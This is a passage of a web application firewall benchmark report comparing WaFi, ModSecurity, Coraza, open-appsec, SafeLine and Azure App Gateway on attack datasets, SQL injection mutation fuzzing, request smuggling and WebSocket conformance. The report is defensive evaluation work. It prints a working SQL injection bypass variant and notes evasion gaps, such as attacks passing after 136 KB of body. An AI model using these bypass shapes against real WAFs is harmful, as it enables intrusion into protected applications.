- Without the body checks, the XML requests (a DOCTYPE with internal
  entities) pass every CRS engine: WaFi's and Coraza's parsers refuse the
  document (a body error, nothing inspected), libmodsecurity's reads it and
  no PL1 rule matches the element. JSON with a NUL byte after a key passes
  WaFi and nginx the same way (a body error in WaFi, none reported by
  libmodsecurity, whose parser stops there).
- The numbers above are a clean rerun after the window when orphaned
  scripts switched engines on other rigs; they are identical to the first
  run.
- The backend's router (nginx with underscores and invalid header names
  allowed) changes little: 92 pairs parsed against 86 straight.

#### E15 adversarial SQL injection mutation (2026-12-28)

60 SQL injection seeds (E9's PayloadsAllTheThings and SecLists files, a
seeded shuffle, the first 60 AutoSpear's parser takes), each as the `id`
query argument; the engines with the request body checks (`-rec`, the same
as `waf.conf.in` since `a1acf47`; Envoy: Coraza's recommended configuration
and its CRS 4.14). AutoSpear: Monte-Carlo tree search guide, 10 attempts of
up to 10 steps; WAF-A-MoLE: 50 rounds of 20 mutants. Seed 7. wafi-gateway
`4979720`.

| | WaFi | nginx + ModSecurity | Caddy + Coraza | Envoy + Coraza |
| --- | ---: | ---: | ---: | ---: |
| seeds passed unmutated (the CRS at PL1 does not see them) | 14 | 14 | 14 | 14 |
| AutoSpear: bypass found, of the 46 blocked | 5 (10.9%) | 5 (10.9%) | 5 (10.9%) | 5 (10.9%) |
| WAF-A-MoLE: bypass found, of the 46 blocked | 11 (23.9%) | 11 (23.9%) | 11 (23.9%) | 11 (23.9%) |
| WAF-A-MoLE: median queries to a bypass | 114 | 114 | 114 | 33 |

- **The rule set decides, not the engine.** WaFi, nginx and Caddy run the
  same CRS 4.32 and the same libinjection decisions on a query argument:
  the fuzzers found the same bypasses for the same seeds, with the same
  number of queries (AutoSpear 107,734, WAF-A-MoLE 17,261 on each). Envoy's
  older CRS differs in which seeds fall (WAF-A-MoLE: 11 again, but three
  different seeds) and how fast.
- The variants that pass are UNION and stacked-query payloads with case
  changes, inline comments carrying words and numbers written in hex
  (`unION All/**;hk**/selecT/*…**/'INJ'||'ECT'||'XXX',2,3,0x4,…--`): what
  the CRS at PL1 leaves to libinjection, which these shapes evade. Higher
  paranoia levels add the rules that score them.
- The variants are the tools' claims of semantic equivalence; they were
  not executed against a database.
- Against a WAF that answers only blocked or passed, WAF-A-MoLE's search
  never finds a better mutant than its parent and keeps mutating the seed
  one step at a time: it is the tool's own algorithm, reported as is.
- Tools: AutoSpear `97e7163`, WAF-A-MoLE `4a2cb94` (only their mutation
  code runs: AutoSpear's attacker and SQL tree, WAF-A-MoLE's SqlFuzzer);
  Python dependencies on the client as recorded in
  `$OUT/mutation/pip-freeze.txt` (numpy, sqlparse, randomwords,
  Levenshtein, sql-metadata).

#### E16 HttpParamsDataset (2026-12-28)

HttpParamsDataset (github.com/Morzeux/HttpParamsDataset `926670a`, MIT):
all 31,067 labelled parameter values, each as the `q` query argument; same
engines, build and rig as E13 (clean rerun).

| | WaFi | nginx + ModSecurity | Caddy + Coraza | Envoy + Coraza |
| --- | ---: | ---: | ---: | ---: |
| SQL injection stopped (10,852) | **99.9%** | **99.9%** | **99.9%** | **99.9%** |
| XSS (532) | 97.2% | 97.2% | 97.2% | **97.4%** |
| path traversal (290) | **62.8%** | **62.8%** | **62.8%** | 59.3% |
| command injection (89) | **49.4%** | **49.4%** | **49.4%** | **49.4%** |
| all attacks (11,763) | **98.5%** | **98.5%** | **98.5%** | 98.4% |
| normal values blocked (19,304) | **0** | **0** | **0** | 2 |

- The set is easy for the CRS: its SQL injection is mostly classic
  tautologies and UNIONs; the path-traversal and command values that pass
  are fragments without a traversal to a known file or a shell construct
  PL1 scores. Again the CRS 4.32 engines agree to the request.

#### E13, E15 and E16 through the default gateway (2026-12-31)

The gateway as it ships, the CRS with the semantic rules blocking
(`wafi-default`, made from `wafi-waf` by `scripts/eval/lib/env.sh`), against
the CRS alone (`wafi-waf`, as the other engines run it); same tools, pins and
seeds as on 2026-12-28. The first run, wafi-gateway `179d4f8`, found two gaps
in the default rules; they are fixed, and E13 and WAF-A-MoLE were run again
on `1f1dc317`. Everything else in this section is from `179d4f8`.

- **A body without a `Content-Type`** (waf-bypass's body zone sends its
  bodies so) was split into form arguments at `=` and `&`, and the semantic
  rules judged only the pieces, while the CRS's injection rules only score
  under the default. It is now also judged whole (rule 210019).
- **White space written as U+00A0** (UTF-8), in 43 of the 44 variants
  WAF-A-MoLE found, was read by the SQL analyser as part of a word. The SQL
  and shell analysers now read the Unicode space separators as spaces.

**E13 waf-bypass** (6,810 attack tests, 19 false-positive tests):

| attack tests let through | default, `179d4f8` | default, `1f1dc317` | CRS alone |
| --- | ---: | ---: | ---: |
| XSS | 1,543 | 1,195 | **1,179** |
| SQLi | 94 | **90** | 122 |
| RCE | 86 | **83** | 115 |
| SSRF | 34 | **34** | 57 |
| NoSQLi | 21 | 16 | **14** |
| SSTI | 7 | **7** | 80 |
| LFI | 14 | **14** | 51 |
| open redirect | 30 | 30 | **13** |
| SSI, RFI, LDAP, CM, API, GraphQL, MFD, Misc, UWA | 27 | **27** | 140 |
| **all** | 1,856 (27.3%) | **1,496 (22.0%)** | 1,771 (26.0%) |
| false-positive tests blocked (of 19) | 0 | **0** | 9 |

| the same by zone | default, `179d4f8` | default, `1f1dc317` | CRS alone |
| --- | ---: | ---: | ---: |
| arguments | 586 | 586 | **446** |
| body | 628 | 268 | **8** |
| cookie | 237 | **237** | 490 |
| header | 213 | **213** | 569 |
| `Referer` | 59 | **59** | 113 |
| URL | 67 | 67 | **50** |
| `User-Agent` | 66 | **66** | 95 |

- The two let through different tests: on `1f1dc317`, 972 only the default
  lets through, 1,247 only the CRS alone, 524 both (on `179d4f8`: 1,332,
  1,247, 524). The fixes refuse 360 tests the default let through and let
  through none it refused.
- Of the 972 that only the default lets through, 807 are XSS.

**E15 mutation** (60 seeds, 47 blocked unmutated by the default):

| bypass found | default, `179d4f8` | default, `1f1dc317` | CRS 4.32 engines (2026-12-28) |
| --- | ---: | ---: | ---: |
| AutoSpear | **2 of 47 (4.3%)** | not run again | 5 of 46 (10.9%) |
| WAF-A-MoLE | 44 of 47 (93.6%) | 12 of 47 (25.5%) | **11 of 46 (23.9%)** |

The 12 variants left are mostly ones rewritten with comments.

**E16 HttpParamsDataset** (31,067 values):

| | default | default, `block_at = "high"` | CRS alone |
| --- | ---: | ---: | ---: |
| all attacks stopped (11,763) | 96.8% | 96.1% | **98.5%** |
| SQL injection (10,852) | 98.6% | 98.2% | **99.9%** |
| XSS (532) | 79.7% | 76.3% | **97.2%** |
| path traversal (290) | **66.2%** | **66.2%** | 62.8% |
| command injection (89) | **79.8%** | 56.2% | 49.4% |
| normal values blocked (19,304) | 0 | 0 | 0 |

The sender now keeps its connections (`attackset.py`, `--new-conn` for the
old way): the 31,067 requests take under 10 s instead of about 9 minutes,
and on 3,000 of them both ways gave every request the same status.

#### The semantic rules' `block_at = "high"` (2026-12-31)

`waf.semantic.block_at = "high"` (`wafi-high`) refuses on High findings only;
the default also refuses Medium ones (#114). Same build and rig as above.

| | default (`medium`) | `high` |
| --- | ---: | ---: |
| E7 BlazeHTTP attacks blocked (658) | **92.86%** | 82.22% |
| E7 BlazeHTTP benign blocked (33,219) | 4.85% (1,611) | 4.84% (1,607) |
| E2 GoTestWAF score (true positive / true negative) | **71.80** (74.66 / 97.87) | 67.41 (69.23 / **100**) |
| E9 payloads stopped (5,548; 403 or refused) | **67.9%** | 57.9% |
| E9 CSIC anomalous stopped (3,000) | 25.7% | 25.4% |
| E9 CSIC normal blocked (3,000) | 0 | 0 |

On these sets `high` gives up about 10 points of detection and removes few
false positives: BlazeHTTP's blocked benign requests are mostly the access
policy's (rule 920420, content type not allowed), which `block_at` does not
touch.

#### The v0.2.0 release through the external suites (2027-01-01)

The released `wafi-gateway-0.2.0-linux-x86_64.tar.gz` (SHA-256 `c70317a6…`,
build attestation verified), the CRS 4.32.0 with the semantic rules
blocking. Two ways:

- the repository's scripts on a rig, as above (`LEVELS=default
  blazehttp.sh wafi`, `datasets.sh wafi-default`);
- wafi-datasets' own harness (`wafi-ds benchmark replay`, engine
  `wafi-crs+semantic`, commit `9f922e5`) on one machine
  (`scripts/eval/waf/wafids.sh <wafi-gateway> <out>`). Its CVE requests
  are `attackset.py build cve`'s.

The locked holdout was not used (the release's one use is the release
workflow's).

| rig scripts | v0.2.0 | `dev` on 2026-12-31 (`default`) |
| --- | ---: | ---: |
| E7 BlazeHTTP attacks blocked (658) | **93.16%** (613) | 92.86% |
| E7 BlazeHTTP benign blocked (33,219) | 4.86% (1,616) | 4.85% (1,611) |
| E9 payloads stopped (5,548; 403 or refused) | 68.0% | 67.9% |
| E9 CSIC anomalous stopped (3,000) | 25.7% | 25.7% |
| E9 CSIC normal blocked (3,000) | 0 | 0 |
| E10 CVE PoCs stopped (35) / benign look-alikes blocked (6) | **35 / 0** | 35 / 0 (in process) |
| E16 HttpParams attacks stopped (11,763) / normal blocked (19,304) | 96.8% / 0 | 96.8% / 0 |

- E9 by class: SSTI 99.0%, XXE 91.2% (82 of 102 bodies refused before the
  rules), NoSQL 82.7%, SQLi 74.0%, path traversal 72.7%, XSS 59.2%, command
  injection 55.0%, LDAP 38.3%; in a header 50.8%, in a query, form or JSON
  value 73.1%.
- E16 by class: SQL injection 98.6%, XSS 79.7%, path traversal 66.2%,
  command injection 79.8%, each as on 2026-12-31.
- E7's benign requests blocked are still mostly rule 920420 (1,414: a
  content type not in the allowed list). BlazeHTTP's official binary, as
  published, now reports the same numbers: its probe request is answered
  403.

| `wafi-ds` replay | v0.2.0, sample | v0.2.0, all | leaderboard, 2026-12-30 (`e758735`), sample |
| --- | ---: | ---: | ---: |
| BlazeHTTP attacks, 403 / any refusal | 91.19% / 91.64% | 91.19% / 91.64% | 91.03% / 91.49% |
| BlazeHTTP benign, 403 / any refusal | 5.04% / 5.09% | 4.87% / 4.93% | 5.02% / 5.07% |
| HttpParams attacks / normal, 403 | 97.16% / 0 | 96.84% / 0 | 97.16% / 0 |
| CVE PoCs (35) / benign look-alikes (6) | 34 / 0 | | 32 / 0 |

The harness samples 5,000 requests of each set (all BlazeHTTP attacks, and
2,500 HttpParams attacks and normal values each); "all" is every request.

- It sends every request with its `Connection` header replaced by
  `close`, which takes the F5 iControl PoC (CVE-2022-1388) apart: the one
  CVE not blocked there is blocked by the rig, which sends it unaltered.
  The same rewriting is part of why it blocks fewer BlazeHTTP attacks than
  the rig's tool.
- 31 benign BlazeHTTP requests got no answer within its 10 s: each is a
  recorded `POST` whose `Content-Length` is longer than its body, so the
  gateway waits for the rest.

No crash or panic in any run.

### WAFs without the CRS: open-appsec and SafeLine (2026-12-28)

Two free WAFs that detect without the OWASP CRS, installed on the rig's
proxy machine by `scripts/perf/proxies/comparators.sh` as `bench-proxy`
engines and run by `all.sh comparators` (GoTestWAF, BlazeHTTP, evasion,
datasets). How each works: [waf/beyond-crs.md](../waf/beyond-crs.md).

| Engine | Version | Licence | Detection | Settings |
| --- | --- | --- | --- | --- |
| open-appsec (Check Point) | 1.1.38, images pinned by digest | Apache-2.0 | machine learning (the free basic model; the advanced one needs an account) | the vendor's prevent policy (`config/linux/v1beta2/prevent`, pinned by SHA-256): prevent-learn, web attacks blocked from "high" confidence; cloud logging off |
| SafeLine CE (Chaitin) | 9.4.7, the vendor's installer | free; sources GPL-3.0 | semantic analysis | one site on :443, protection at its defaults (blocking, every detection module at its default) |

Each terminates TLS with the rig's certificate and proxies to the same
backend as the CRS engines; the CRS engines' rows are their PL1 benchmark
WAFs (E2, E5 and E7 from the run of 2026-12-27/28, E9 and E10 above).

| | WaFi | nginx + ModSecurity | open-appsec | SafeLine |
| --- | ---: | ---: | ---: | ---: |
| GoTestWAF score | 63.96 | 63.88 | **87.71** | 58.28 |
| GoTestWAF true positives / true negatives | 48.81 / 92.91 | 48.52 / 92.91 | **92.14** / 58.87 | 47.29 / **100** |
| BlazeHTTP attacks blocked | 78.42% | 78.42% | **91.49%** | 70.67% |
| BlazeHTTP benign blocked | 15.09% | 14.99% | 20.80% | **0.05%** |
| BlazeHTTP accuracy | 84.78% | 84.88% | 79.44% | **99.38%** |
| evasion (E5/E6): attacks reaching the backend, of 165 | **5** | 21 | 6 | 63 |
| E9 payloads stopped | 58.3% | 57.9% | **84.7%** | 32.7% |
| E9 payloads in a header | 24.2% | 24.0% | **83.9%** | 17.8% |
| E9 CSIC anomalous stopped | **35.5%** | **35.5%** | 21.0% | 11.4% |
| E9 CSIC normal blocked | 4.8% | 4.8% | 2.6% | **0%** |
| E10 CVE PoCs stopped, of 35 | **32** | **32** | 28 | 10 |
| E10 benign look-alikes blocked, of 6 | 1 | 1 | 2 | **0** |

- **No engine wins everywhere.** open-appsec detects the most (GoTestWAF,
  BlazeHTTP, the payload lists, headers) and blocks the most legitimate
  traffic: 20.8% of BlazeHTTP's benign requests, 41% of GoTestWAF's
  true-negative set. SafeLine blocks almost no legitimate traffic and
  misses the most attacks: Log4Shell in all ten variants, both Spring4Shell
  PoCs, two of the three Text4Shell ones, two of the four path-traversal
  PoCs (the other two its front refuses as malformed) and 95% of the
  path-traversal payloads. Its BlazeHTTP numbers match Chaitin's own
  published ones for the free edition (71.65% detection, 0.07% false
  positives). WaFi with the CRS at PL1 has the fewest evasions and the most
  CVE PoCs and CSIC attacks stopped, but trails open-appsec on raw
  detection and SafeLine on false positives.
- **open-appsec learns, so runs are not reproducible without a reset.** In
  prevent-learn mode it adapts to the traffic it sees: replaying the
  payload set against one deployment, the second run blocked 4,168
  against the first run's 4,508. Every `bench-proxy openappsec-waf`
  therefore starts a fresh deployment (containers and learned state
  removed). From fresh state, two runs of the payload set blocked 4,429
  and 4,440 of 5,548, with 87 verdicts (1.6%) differing between them: its
  results carry about that much noise. Its NGINX attachment also fails
  open (a 50 ms verdict timeout, the vendor's default), which cannot be
  seen from outside; the runs saw no errors or 5xx statuses.
- **Start-up needs care.** SafeLine answered the readiness attack with 403
  once at start-up, then passed every request until its management service
  had pushed the policy (about 30 s later). A first BlazeHTTP run went
  through it unexamined (0% detection) and was discarded; the start hook
  now waits for the management service and five consecutive blocks.
- GoTestWAF refuses to test an engine that passes its one pre-check
  attack, as open-appsec does; `gotestwaf.sh` passes `--skipWAFBlockCheck`
  for every engine (no change for engines that block it).
- Time per request (BlazeHTTP, 32 connections): open-appsec 36.9 ms,
  SafeLine 17.0 ms, WaFi 10.8 ms. The comparators run in containers
  (SafeLine's tengine and open-appsec's NGINX on the host network), so
  these are indicative only.

### Azure Application Gateway WAF (2026-12-28; a paid test, approved once)

Azure's own gateway and WAF beside WaFi and nginx + ModSecurity, every
engine of a scenario on one rig (`scripts/waf/azure-appgw/`: `appgw.sh`
creates and deletes the gateway, `engine.sh` makes it a `bench-proxy`
engine, `run.sh` runs the scenarios, `limits.sh` probes large bodies,
`summary.py` writes the tables below). Raw results, per-sample statuses
and the gateway's metrics: `~/wafi-work/reports/eval/appgw-20261228/`.
Which Azure WAF rules WaFi can run: [waf/azure-coverage.md](../waf/azure-coverage.md).

**Setup.**
- **The gateway:** Application Gateway **WAF_v2**, southeastasia,
  autoscale 2–10 instances, HTTP/2 on, an HTTPS listener (self-signed RSA
  2048 certificate for `bench.test`) on a **private frontend**
  (10.0.250.10, a subnet of the rigs' VNet; the public IP WAF_v2 requires
  had no listener and its network security group admitted nothing from the
  internet); backend: the rig's bench nginx, the same upstream as every
  engine.
- **The WAF policy:** managed **DRS 2.1** (Microsoft's Default Rule Set,
  based on CRS 3.3.2 plus Microsoft's own rules), prevention mode, anomaly
  scoring, request body inspection on, body limit 2,000 KB and file upload
  limit 4,000 MB (Azure's maxima); the body *inspection* limit stayed at
  its default, 128 KB; bot manager off.
- **Reaching it:** for the efficacy and protocol scenarios, `appgw-waf` is
  an L4 passthrough (HAProxy in TCP mode) on the proxy machine, so the
  scripts ran unchanged (TLS, HTTP/2 and the WAF are the gateway's). The
  capacity run went straight to the private frontend (`TARGET_OVERRIDE`).
- **The others:** wafi-gateway `b432894` and nginx 1.24 + libmodsecurity
  3.0.12, each with CRS 4.32 (`-waf`) and with **CRS 3.3.2** (`-waf33`, DRS
  2.1's base), PL1, threshold 5, with the request body checks
  200002–200004.
- **Not run:** no flood, DoS or attack-resilience scenario (`exhaust`,
  `slowhttp`, HTTP/2 floods): Microsoft's penetration-testing rules forbid
  DoS testing even of your own resources
  (learn.microsoft.com/azure/security/fundamentals/pen-testing).
- **Cost:** the gateway ran from about 06:26 to 09:00 UTC (about 2.6 h,
  billing from provisioning). Retail prices (southeastasia, WAF v2): fixed
  US$0.468/h, capacity unit US$0.0144/h; autoscale's 2-instance minimum
  reserves about 20 capacity units and the peak was 23.6, so about US$1.2
  fixed + US$0.8 capacity units, **about US$2** (an estimate from the hours
  and prices). Paid services are otherwise not used (docs/development/decisions.md,
  2026-12-28).

In every table below the columns are: App Gateway with DRS 2.1; WaFi with
CRS 4.32; WaFi with CRS 3.3.2; nginx + ModSecurity with CRS 4.32; nginx +
ModSecurity with CRS 3.3.2. A dash means not run.

**GoTestWAF (E2)**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| score | 54.1 | 63.97 | 50.59 | 63.92 | 50.56 |
| true-positive / true-negative | 51.19 / 36.88 | 48.87 / 92.91 | 40.09 / 76.6 | 48.65 / 92.91 | 39.97 / 76.6 |

**BlazeHTTP (E7), judged by 403**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| attacks blocked | 79.03% | 78.12% | 73.86% | 78.12% | 71.12% |
| benign blocked | 26.38% | 15.05% | 12.7% | 14.98% | 5.95% |
| average ms a request | 126.33 | 10.41 | 11.05 | 57.44 | 46.54 |

**The production mix (E3)**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| legitimate refused (method policy apart) | 16 | 16 | 17 | 16 | 17 |
| attacks blocked | 23 of 26 | 24 of 26 | 23 of 26 | 24 of 26 | 23 of 26 |

**Evasion (E5/E6, 165 attacks)**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| reached the backend | 24 | 5 | 10 | 6 | 21 |
| detected (403) | 140 | 140 | 135 | 138 | 123 |

**Attack datasets (E9, E10, E16)**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| E9 payloads stopped | 62.5% | 59.8% | 55.1% | 58.9% | 54.5% |
| E9 payloads in headers stopped | 22.2% | 24.2% | 21.7% | 24.0% | 21.4% |
| CSIC 2010 anomalous stopped | 32.4% | 35.5% | 31.9% | 35.5% | 31.9% |
| CSIC 2010 normal blocked | 0.1% | 4.8% | 0.0% | 4.8% | 0.0% |
| E10 CVE PoCs stopped | 29 of 35 | 32 of 35 | 23 of 35 | 32 of 35 | 21 of 35 |
| E10 benign look-alikes blocked | 2 of 6 | 1 of 6 | 1 of 6 | 1 of 6 | 1 of 6 |
| E16 HttpParams attacks stopped | 98.4% | 98.5% | 97.7% | – | – |
| E16 HttpParams normal blocked | 0.0% | 0.0% | 0.0% | – | – |

**WAFFLED (E14, 32 bypass shapes)**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| reached a framework, parsed | 0 | 0 | 0 | 4 | 13 |

**nemesida waf-bypass (E13)**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| attacks let through | 2957 | 1762 | 3966 | 1772 | 4710 |
| benign blocked | 6 | 9 | 0 | 9 | 0 |

**SQL injection mutation (E15)**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| AutoSpear: bypass found | 0 of 30 | 2 of 21 | 2 of 21 | – | – |
| WAF-A-MoLE: bypass found | 5 of 30 | 5 of 21 | 5 of 21 | – | – |

**SLO capacity with the WAF (P2, the production mix, from 500 req/s up)**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| p99 ≤ 50 ms, req/s | 0 | 7266 | – | 0 | – |

**Protocol (C1, C2, C8, C4)**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| h2spec failed (of 147) | 26 | 0 | – | 26 | – |
| smuggle.py probes: verdicts | forwarded-raw 2, normalised 6, pipelined 2, rejected 34 | normalised 1, rejected 43 | – | forwarded-raw 1, normalised 3, rejected 40 | – |
| smuggler default: potential desyncs / refused | 0 / 76 of 134 | 0 / 134 of 134 | – | 0 / 91 of 134 | – |
| smuggler exhaustive: potential desyncs / refused | 0 / 331 of 668 | 0 / 668 of 668 | – | 0 / 340 of 668 | – |
| testssl: high / medium / low findings | 0 / 1 / 7 | 0 / 0 / 0 | – | 0 / 1 / 2 | – |

**Large bodies (E6, the status answered)**

| | App Gateway DRS 2.1 | WaFi CRS 4.32 | WaFi CRS 3.3.2 | nginx CRS 4.32 | nginx CRS 3.3.2 |
| --- | ---: | ---: | ---: | ---: | ---: |
| form, attack after 0 KiB | 403 | 403 | – | 403 | – |
| form, attack after 8 KiB | 403 | 403 | – | 403 | – |
| form, attack after 64 KiB | 403 | 403 | – | 403 | – |
| form, attack after 120 KiB | 403 | 403 | – | 403 | – |
| form, attack after 136 KiB | 200 | 400 | – | 400 | – |
| form, attack after 256 KiB | 200 | 400 | – | 400 | – |
| form, attack after 1024 KiB | 200 | 400 | – | 400 | – |
| form, attack after 1900 KiB | 200 | 400 | – | 400 | – |
| form, attack after 2100 KiB | 403 | 400 | – | 400 | – |
| json, attack after 0 KiB | 403 | 403 | – | 403 | – |
| json, attack after 8 KiB | 403 | 403 | – | 403 | – |
| json, attack after 64 KiB | 403 | 403 | – | 403 | – |
| json, attack after 120 KiB | 403 | 403 | – | 403 | – |
| json, attack after 136 KiB | 200 | 400 | – | 400 | – |
| json, attack after 256 KiB | 200 | 400 | – | 400 | – |
| json, attack after 1024 KiB | 200 | 400 | – | 400 | – |
| json, attack after 1900 KiB | 200 | 400 | – | 400 | – |
| json, attack after 2100 KiB | 403 | 400 | – | 400 | – |
| multipart, attack after 1024 KiB | 403 | 403 | – | 403 | – |
| multipart, attack after 10240 KiB | 403 | 403 | – | 403 | – |
| multipart, attack after 102400 KiB | 403 | 413 | – | 413 | – |

**Reading the tables.**
- **Rule set against engine.** With the same CRS, WaFi and nginx +
  ModSecurity agree within a point on detection (as everywhere in this
  evaluation); DRS 2.1 is closest to the CRS 3.3.2 columns. Against those,
  App Gateway detects more (BlazeHTTP 79.0% against 73.9%, payloads 62.5%
  against 55.1%, CVE PoCs 29 against 23; every one of the 30 SQL injection
  seeds blocked before mutation) and blocks far more legitimate traffic
  (BlazeHTTP 26.4% against 12.7% and 6.0%; GoTestWAF's benign set 36.9%
  passed against 76.6%): Microsoft's rules add detection and false
  positives alike. CRS 4.32 on WaFi comes within a point of App Gateway's
  detection (78.1% against 79.0%) with 15.1% benign blocked against 26.4%.
- **Evasions:** 24 of 165 reached the backend through App Gateway, 5
  through WaFi with CRS 4.32 and 10 with CRS 3.3.2.
- **Large bodies:** App Gateway inspects the first 128 KB of a body: an
  attack after 136 KB of a form or JSON body **passed (200)** up to its
  2,000 KB body limit, beyond which it refused (403). WaFi and nginx refuse
  such bodies (400: `SecRequestBodyNoFilesLimit` 128 KiB with rule 200002),
  and WaFi refuses a 100 MB upload (413, its body limit). App Gateway
  inspected a form field after a file of up to 100 MB in a multipart body.
- **Latency:** BlazeHTTP's average per request through App Gateway was 126
  ms against 10 ms for WaFi and 57 ms for nginx (the same client, one rig;
  the gateway's path adds a VNet hop and the passthrough). In the capacity
  run App Gateway did not meet the 50 ms p99 SLO at the first step, 500
  req/s (p50 9.6 ms, p99 221 ms; at 625 req/s p99 303 ms), so its capacity
  reads 0 from 500 up; a lower start was not measured. WaFi held 7,266
  req/s within the SLO; nginx + ModSecurity also missed it at 500 req/s.
  Autoscale reached 23.6 capacity units at its peak.
- **Protocol:** App Gateway fails the same 26 h2spec cases as nginx (WaFi
  0), forwards 2 of the smuggling probes raw where WaFi forwards none, and
  shows no smuggler desync; testssl finds one medium item (no security
  headers) and seven low ones.

**Open questions (not analysed).**
- **BlazeHTTP's official mode** gives WaFi 1.22% detection and 0.06% false
  positives: its calibration probe (a GET whose query holds raw `"`, `<`,
  `>`) is answered 400 by WaFi's HTTP parser, even without the WAF, so the
  binary counts only 400s as blocks. The block-by-403 rows above are the
  comparable ones.
- **Why App Gateway blocks so much legitimate traffic** (BlazeHTTP 26.4%,
  GoTestWAF 36.9% of the benign set passed): diagnostics were off (Log
  Analytics is paid), so the rules are unknown; the per-sample statuses
  are kept (`blazehttp-appgw-status.txt`: 24,594 × 200, 9,282 × 403, 1 ×
  400).
- **WaFi with CRS 3.3.2 blocks 12.7% of BlazeHTTP's benign set against
  nginx's 6.0%** with the same rules (with CRS 4.32 they are equal). A
  local engine replay (`replay_raw`) of the same set with CRS 3.3.2 gives
  8.75%, closer to nginx; the gateway path adds the rest (920420 matched
  3,657 times on the rig against 1,438 for nginx). Not explained yet.

### Protocol correctness

The engines other than WaFi are those of the proxy kit
([benchmarks/proxy-cases.md](proxy-cases.md), "Environment").

#### C1 h2spec

WaFi fails none of h2spec's 147 strict cases; nginx fails 26, Envoy 12,
Caddy 4, HAProxy 0 (2026-12-28; benchmarks/proxy-results.md).

#### C2 request smuggling over HTTP/2 and HTTP/3 (2026-12-29)

`smuggle.sh wafi-h3 caddy haproxy-h3 envoy-h3`: the 19 downgrade probes of
`smuggle.py`, each over HTTP/2 (ids 1001–1019) and HTTP/3 (2001–2019), to
an HTTP/1.1 backend. No engine let a hidden request reach the backend (no
desync), nor forwarded CR, LF, NUL, `transfer-encoding` or another host:

| | WaFi | Caddy | HAProxy | Envoy |
| --- | ---: | ---: | ---: | ---: |
| HTTP/2: rejected / normalised | 19 / 0 | 17 / 2 | 18 / 1 | 16 / 3 |
| HTTP/3: rejected / normalised | 19 / 0 | 15 / 4 | 19 / 0 | 19 / 0 |

- Normalised: the request reached the backend without the construct.
  Caddy forwards an HTTP/3 body longer than `content-length` (the first 5
  bytes, then resets the stream: `H3.CL/shorter`, `/shorter-two-frames`)
  and one with `content-length: 0` (`H3.CL/zero`, answered 200), and a
  space in `:path` over either version. Envoy forwards the HTTP/2 body
  longer than `content-length` in two frames and the `content-length: 0`
  one (and resets). Caddy, HAProxy and Envoy forward an HTTP/2 `host`
  other than `:authority` (the backend sees the authority).
- WaFi before this date's change (HTTP/3 stream aborts) also rejected all
  19 HTTP/3 probes, but answered the five whose body disagrees with
  `content-length` with 502 (the proxy's answer to a failed body) rather
  than resetting the stream with H3_MESSAGE_ERROR; nothing reached the
  backend. Now every one is reset (0x10e).
- HTTP/1.1 probes of the same run, WaFi: rejected 38, normalised 2.

#### C5 WebSocket (Autobahn|Testsuite 25.10.1, 475 cases, 9.3–9.8 left out)

As a plain proxy every engine (WaFi, nginx, HAProxy, Envoy, Caddy) passes
the frames through and conforms: 472 OK, 3 informational, 0 failed
(2026-12-28).

WaFi with every message inspected, after the inspected relay was rewritten
(2026-12-28, issue #129; the same suite). The relay now runs both
directions at once, agrees permessage-deflate with the client and inflates
its messages for inspection, delivers the upstream's reply in flight
before closing on a protocol error, and fails invalid UTF-8 as its bytes
arrive. The results before the rewrite are in
[History](#history-superseded-results).

| Variant | OK / non-strict / unimplemented / failed |
| --- | ---: |
| plain proxy (`wafi-ws`) | 472 / 0 / 0 / 0 |
| messages inspected (`wafi-wsi`) | 312 / 0 / 0 / 160 |
| inspected, WAF body limits 32 MiB (`wafi-wsil`) | 316 / 1 / 0 / 155 |
| inspected, WAF in detect mode (`wafi-wsid`) | **472 / 0 / 0 / 0** |

- `wafi-wsil`: the 4–16 MiB messages (9.1.4–9.1.6, 9.2.4–9.2.6) pass. Its
  155 failures are the WAF's verdicts, logged one by one (`WebSocket
  connection closed by policy`, reason and close code): 6.7.1 (a NUL byte,
  CRS 920270) and 154 compression cases (12.1, 12.4, 13.\*), whose inflated
  random text and HTML the CRS refuses (932370 136 times, 941xxx XSS rules
  on 12.4's HTML) exactly as it refuses the same text uncompressed.
- In detect mode (`wafi-wsid`), where the same messages are inflated and
  judged but the verdicts only logged, all 475 cases conform as the plain
  proxy does: 472 OK, 3 informational, the compression cases included.
  This is the protocol number; the 2026-12-29 run reproduced it.
- `wafi-wsi` additionally refuses text over the benchmark rules' 128 KiB
  body limit (9.1.2–9.1.6; rule 200002 or the limit itself), as designed.
- The one non-strict case left (4.1.5 in one of three inspected runs: the
  echo of the message before a reserved opcode not received) is timing;
  the other runs passed it.
- Since then, the compression cases run only under `wafi-wsid`
  ([Lessons from earlier runs](#lessons-from-earlier-runs)); binary
  messages are judged by the WAF by default, and `wafi-wsib` runs the
